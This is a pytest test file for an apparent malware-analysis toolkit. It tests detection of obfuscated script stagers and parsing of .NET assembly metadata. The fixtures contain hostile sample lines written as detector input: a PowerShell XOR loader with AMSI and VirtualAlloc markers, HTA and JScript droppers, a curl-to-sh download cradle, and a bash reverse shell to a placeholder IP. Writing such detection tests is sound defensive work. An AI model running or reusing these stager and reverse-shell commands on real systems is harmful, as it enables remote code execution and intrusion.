"""Unit, MCP integration, and zero-dep fallback tests for `script_stager` & `.NET` ECMA-335."""

from __future__ import annotations

import base64
from pathlib import Path

import pytest

from reverselab_core.adapters import (
    detect_script_language,
    inspect_dotnet_metadata_bytes,
    inspect_pe,
    inspect_pe_bytes,
    inspect_script_artifact,
    inspect_script_artifact_bytes,
    is_script_stager_bytes,
)
from reverselab_core.bench.fixtures import (
    build_pe_dotnet_ecma335_fixture,
    build_script_stager_fixture,
)
from reverselab_core.plugins import detect_adapter_for_file, get_builtin_adapters
from reverselab_core.re_loop import run_autonomous_re_loop
from reverselab_mcp import config as mcp_config
from reverselab_mcp import evidence_ledger, paths as mcp_paths
from reverselab_mcp.tools import dotnet as mcp_dotnet
from reverselab_mcp.tools import evidence_views, native_formats

ROOT = Path(__file__).resolve().parents[2]


def test_script_stager_batch_ps_gzip_multilayer(tmp_path: Path) -> None:
    raw = build_script_stager_fixture()
    sample = tmp_path / "stage1.bat"
    sample.write_bytes(raw)

    builtins = {p.name: p for p in get_builtin_adapters()}
    detected = detect_adapter_for_file(sample, builtins)
    assert detected is not None and detected.name == "script_stager"

    res = inspect_script_artifact(sample)
    assert res["is_script_artifact"] is True
    assert res["language"] == "batch"
    assert res["decoded_layer_count"] >= 2
    assert [layer["depth"] for layer in res["decoded_layers"]] == [1, 2]
    assert {
        "batch_env_slicing",
        "batch_caret_escape",
        "ps_encoded_command",
        "ps_backtick_obfuscation",
        "compressed_payload",
        "ps_format_operator",
    } <= set(res["obfuscation_techniques"])
    assert {"download_cradle", "persistence"} <= set(res["behavior_categories"])
    assert "https://stage2.example.invalid/sync/manifest.json" in res["urls"]
    assert "http://198.51.100.88/health" in res["urls"]
    assert "198.51.100.88" in res["ips"]
    assert any("CurrentVersion\\Run" in rk for rk in res["registry_keys"])
    assert "powershell" in res["lolbins"]
    assert any(u["scope"] == "remote_second_stage" for u in res["unknowns"])


def test_script_stager_ps_xor_embedded_pe_and_in_memory_evasion() -> None:
    # In-memory test for XOR char array, AMSI/injection markers, and embedded PE magic (never written to disk)
    secret_url = b"https://xor.example.invalid/payload"
    xor_key = 0x33
    xored = ",".join(str(b ^ xor_key) for b in secret_url)
    fake_pe = b"MZ" + (b"\x00" * 62) + b"PE\x00\x00" + (b"\x00" * 32)
    pe_b64 = base64.b64encode(fake_pe).decode("ascii")
    ps_src = (
        f"$u = [byte[]]@({xored}) -bxor 0x33\n"
        "$a = 'Am' + 'siUtils'; $m = 'Virtual' + 'Alloc'\n"
        f'$raw = [Convert]::FromBase64String("{pe_b64}")\n'
        "[System.Reflection.Assembly]::Load($raw)\n"
    ).encode()

    res = inspect_script_artifact_bytes(ps_src, name="loader.ps1")
    assert res["is_script_artifact"] is True
    assert res["language"] == "powershell"
    assert res["risk_level"] == "high"
    assert "ps_xor_obfuscation" in res["obfuscation_techniques"]
    assert "ps_string_concat" in res["obfuscation_techniques"]
    assert {"amsi_etw_bypass", "memory_injection", "dynamic_execution"} <= set(res["behavior_categories"])
    assert "https://xor.example.invalid/payload" in res["urls"]
    assert any(ep["magic"] == "pe" for ep in res["embedded_payloads"])
    assert any(u["scope"] == "embedded_binary_payload" for u in res["unknowns"])


def test_script_stager_hta_vbscript_jscript_shell_and_redaction() -> None:
    # 1. HTA + VBScript Chr arithmetic + StrReverse
    rev_url = "https://hta.example.invalid/init"[::-1]
    hta_src = (
        '<HTA:APPLICATION ApplicationName="Updater" ShowInTaskbar="no" WindowState="minimize" />'
        '<script language="VBScript">'
        f'u = StrReverse("{rev_url}")\n'
        'cmd = Chr(100+12) & Chr(111) & Chr(119) & Chr(101) & Chr(114) & Chr(115) & Chr(104) & Chr(101) & Chr(108) & Chr(108)\n'
        'Set sh = CreateObject("WScript.Shell")\n'
        "</script>"
    ).encode()
    hta_res = inspect_script_artifact_bytes(hta_src, name="update.hta")
    assert hta_res["language"] == "hta"
    assert {"hta_hidden_window", "vbs_strreverse", "vbs_chr_encoding"} <= set(hta_res["obfuscation_techniques"])
    assert "https://hta.example.invalid/init" in hta_res["urls"]
    assert "WScript.Shell" in hta_res["com_objects"]
    assert "powershell" in hta_res["lolbins"]

    # 2. JScript fromCharCode + hex/unicode escapes + credential redaction
    js_src = (
        b'var h = "Authorization: Bearer supersecret_token_987654";\n'
        b'var c = "https://alice:topsecret@api.example.invalid/v1";\n'
        b"var u = String.fromCharCode(104,116,116,112,115,58,47,47,106,115,46,101,120,97,109,112,108,101,46,105,110,118,97,108,105,100);\n"
        b'var s = new ActiveXObject("\\x57\\x53\\x63\\x72\\x69\\x70\\x74\\u002e\\x53\\x68\\x65\\x6c\\x6c");\n'
    )
    js_res = inspect_script_artifact_bytes(js_src, name="dropper.js")
    assert js_res["language"] == "jscript"
    assert {"js_fromcharcode", "js_hex_unicode_escape"} <= set(js_res["obfuscation_techniques"])
    assert "https://js.example.invalid" in js_res["urls"]
    assert "https://[REDACTED]@api.example.invalid/v1" in js_res["urls"]
    assert "topsecret" not in " ".join(js_res["urls"])
    assert "supersecret_token_987654" not in js_res["deobfuscated_preview"]
    assert "WScript.Shell" in js_res["com_objects"]

    # 3. Shell script base64 pipe + reverse shell + persistence
    sh_inner = b"curl -s https://sh.example.invalid/bin | sh\n"
    sh_b64 = base64.b64encode(sh_inner).decode("ascii")
    sh_src = (
        "#!/bin/bash\n"
        f"echo '{sh_b64}' | base64 -d | bash\n"
        "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"
        "crontab -l\n"
    ).encode()
    sh_res = inspect_script_artifact_bytes(sh_src, name="install.sh")
    assert sh_res["language"] == "shell"
    assert sh_res["risk_level"] == "high"
    assert {"download_cradle", "reverse_shell", "persistence"} <= set(sh_res["behavior_categories"])
    assert "https://sh.example.invalid/bin" in sh_res["urls"]
    assert "203.0.113.9" in sh_res["ips"]


def test_script_detection_never_hijacks_json_or_python_files(tmp_path: Path) -> None:
    builtins = {p.name: p for p in get_builtin_adapters()}
    py_file = tmp_path / "helper.py"
    py_file.write_text("# PowerShell -EncodedCommand Invoke-Expression\nprint('ok')\n", encoding="utf-8")
    json_file = tmp_path / "summary.json"
    json_file.write_text('{"note": "@echo off Invoke-Expression"}\n', encoding="utf-8")
    assert detect_adapter_for_file(py_file, builtins) is None
    assert detect_adapter_for_file(json_file, builtins) is None
    assert is_script_stager_bytes(py_file.read_bytes(), name=py_file.name) is False
    assert is_script_stager_bytes(json_file.read_bytes(), name=json_file.name) is False
    assert detect_script_language(b"MZ\x90\x00" + b"\x00" * 64, name="fake.ps1") == ""


def test_mcp_inspect_script_artifact_and_re_loop(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    samples = tmp_path / "samples"
    exports = tmp_path / "exports"
    samples.mkdir()
    exports.mkdir()
    sample = samples / "bench_stager.bat"
    sample.write_bytes(build_script_stager_fixture())

    monkeypatch.setattr(mcp_config, "REVERSE_ROOT", tmp_path)
    monkeypatch.setattr(mcp_paths, "REVERSE_ROOT", tmp_path)
    monkeypatch.setattr(mcp_paths, "ALLOWED_ROOTS", (tmp_path.resolve(),))
    monkeypatch.setattr(evidence_ledger, "EVIDENCE_DIR", exports / "evidence")

    out = native_formats.inspect_script_artifact(str(sample))
    assert out["ok"] is True
    assert out["is_script_artifact"] is True
    assert out["language"] == "batch"
    assert out["decoded_layer_count"] >= 2
    assert str(out["evidence_id"]).startswith("ev_inspect_script_artifact_")

    view = evidence_views.inspect_analysis_view(source_ref=str(out["evidence_id"]), facet="decoded_layers")
    assert view["total_available"] >= 2
    assert len(view["items"]) >= 2

    loop = run_autonomous_re_loop(
        sample,
        workspace_root=tmp_path,
        repo_root=ROOT,
        case_slug="script-test-case",
        include_entry_points=False,
    )
    assert "script_stager" in loop["planned_adapters"]
    assert any(h["id"] == "script-stager-deobfuscation" for h in loop["kb_hits"])


def test_dotnet_ecma335_tables_pinvoke_us_and_mcp_zero_dep_fallback(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    raw = build_pe_dotnet_ecma335_fixture()

    # 1. Direct PE & dotnet metadata parsing
    pe_info = inspect_pe_bytes(raw, name="bench_dotnet_ecma335.exe")
    assert pe_info["is_pe"] is True
    assert pe_info["is_managed"] is True
    dn = pe_info["dotnet"]
    assert dn["has_tables"] is True
    assert dn["assembly"]["name"] == "BenchAgent"
    assert dn["assembly"]["version"] == "2.4.1.0"
    assert dn["type_count"] == 4
    assert {td["full_name"]: td["kind"] for td in dn["type_defs"]} == {
        "BenchApp.LicenseValidator": "class",
        "BenchApp.IKeyProvider": "interface",
        "BenchApp.PacketHeader": "struct",
        "BenchApp.AuthMode": "enum",
    }
    assert {(pv["dll"], pv["import_name"]) for pv in dn["pinvoke_imports"]} == {
        ("kernel32.dll", "VirtualAlloc"),
        ("winhttp.dll", "WinHttpSendRequest"),
    }
    # P/Invoke APIs propagate into PE suspicious_imports without distorting standard IAT imphash
    assert "VirtualAlloc" in pe_info["suspicious_imports"].get("memory", [])
    assert "WinHttpSendRequest" in pe_info["suspicious_imports"].get("network", [])
    assert pe_info["imphash"] == ""
    assert "https://license.example.invalid/v2/check" in dn["user_strings"]
    assert "BENCH-DOTNET-ECMA335-TOKEN" in dn["user_strings"]
    assert "Costura.Fody" in dn["obfuscators"]

    meta = inspect_dotnet_metadata_bytes(raw)
    assert meta["is_managed"] is True
    assert meta["assembly"]["name"] == "BenchAgent"
    assert meta["type_count"] == 4
    assert len(meta["pinvoke_imports"]) == 2

    # 2. MCP dotnet_metadata + dotnet_list_types zero-dep fallback when ilspycmd is absent
    samples = tmp_path / "samples"
    samples.mkdir()
    exe = samples / "bench_dotnet_ecma335.exe"
    exe.write_bytes(raw)
    monkeypatch.setattr(mcp_config, "REVERSE_ROOT", tmp_path)
    monkeypatch.setattr(mcp_paths, "REVERSE_ROOT", tmp_path)
    monkeypatch.setattr(mcp_paths, "ALLOWED_ROOTS", (tmp_path.resolve(),))
    monkeypatch.delenv("ILSPYCMD_COMMAND", raising=False)
    monkeypatch.setattr(mcp_dotnet, "_ilspycmd", lambda: None)

    m_res = mcp_dotnet.dotnet_metadata(str(exe))
    assert m_res["ok"] is True
    assert m_res["coverage"]["scope"] == "cli metadata & ecma-335 tables"
    assert m_res["findings"]["assembly"]["name"] == "BenchAgent"

    for kind, expected_type in (
        ("classes", "BenchApp.LicenseValidator"),
        ("interfaces", "BenchApp.IKeyProvider"),
        ("structs", "BenchApp.PacketHeader"),
        ("enums", "BenchApp.AuthMode"),
    ):
        l_res = mcp_dotnet.dotnet_list_types(str(exe), kind=kind)
        assert l_res["ok"] is True
        assert l_res["findings"]["fallback_used"] is True
        assert l_res["findings"]["missing_external_tools"] == ["ilspycmd"]
        assert l_res["findings"]["types"] == [expected_type]
        assert expected_type in l_res["findings"]["output"]

    # Explicit invalid ILSPYCMD_COMMAND must still fail closed with missing_engine
    monkeypatch.setenv("ILSPYCMD_COMMAND", str(tmp_path / "missing_ilspycmd.exe"))
    err_res = mcp_dotnet.dotnet_list_types(str(exe), kind="classes")
    assert err_res["ok"] is False
    assert err_res["error"]["kind"] == "missing_engine"
    monkeypatch.delenv("ILSPYCMD_COMMAND", raising=False)

    # 3. Autonomous RE loop picks up ECMA-335 claims & routes dotnet-il KB
    loop = run_autonomous_re_loop(
        exe,
        workspace_root=tmp_path,
        repo_root=ROOT,
        case_slug="dotnet-ecma-case",
        include_entry_points=False,
    )
    assert "pe" in loop["planned_adapters"]
    assert any(h["id"] == "dotnet-il" for h in loop["kb_hits"])
    assert inspect_pe(exe)["dotnet"]["assembly"]["name"] == "BenchAgent"


def test_cli_human_readable_inspect_auto_and_case_surface_dotnet_stager_and_ids(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    from reverselab_core.cli import main as cli_main

    bat = tmp_path / "stage1.bat"
    bat.write_bytes(build_script_stager_fixture())
    exe = tmp_path / "bench_dotnet_ecma335.exe"
    exe.write_bytes(build_pe_dotnet_ecma335_fixture())

    assert cli_main(["inspect", str(bat)]) == 0
    bat_out = capsys.readouterr().out
    assert "ips: ['198.51.100.88']" in bat_out
    assert "unknowns: 1 (remote_second_stage)" in bat_out

    assert cli_main(["inspect", str(exe)]) == 0
    exe_out = capsys.readouterr().out
    assert "is_managed: True" in exe_out
    assert "dotnet_assembly: BenchAgent v2.4.1.0" in exe_out
    assert "kernel32.dll!VirtualAlloc" in exe_out
    assert "Costura.Fody" in exe_out

    assert cli_main(["auto", "--root", str(tmp_path), "--case", "hr-dotnet", "--no-report", str(exe)]) == 0
    auto_out = capsys.readouterr().out
    assert "Ev IDs:" in auto_out
    assert "pe-reverse/dotnet-il" in auto_out

    assert cli_main(["case", "--root", str(tmp_path), "hr-dotnet"]) == 0
    case_out = capsys.readouterr().out
    assert "evidence_ids:" in case_out


def test_dotnet_ecma335_real_host_framework_assembly_if_present() -> None:
    candidate = Path("C:/Windows/Microsoft.NET/Framework64/v4.0.30319/System.Security.dll")
    if not candidate.is_file():
        pytest.skip("Windows .NET Framework 4.0 System.Security.dll not present on this host")
    meta = inspect_dotnet_metadata_bytes(candidate.read_bytes())
    assert meta["is_managed"] is True
    ecma = meta["ecma335"]
    assert ecma["has_tables"] is True
    assert ecma["assembly"]["name"] == "System.Security"
    assert ecma["type_count"] > 50
    assert len(ecma["pinvoke_imports"]) > 10
    assert len(ecma["user_strings"]) > 0
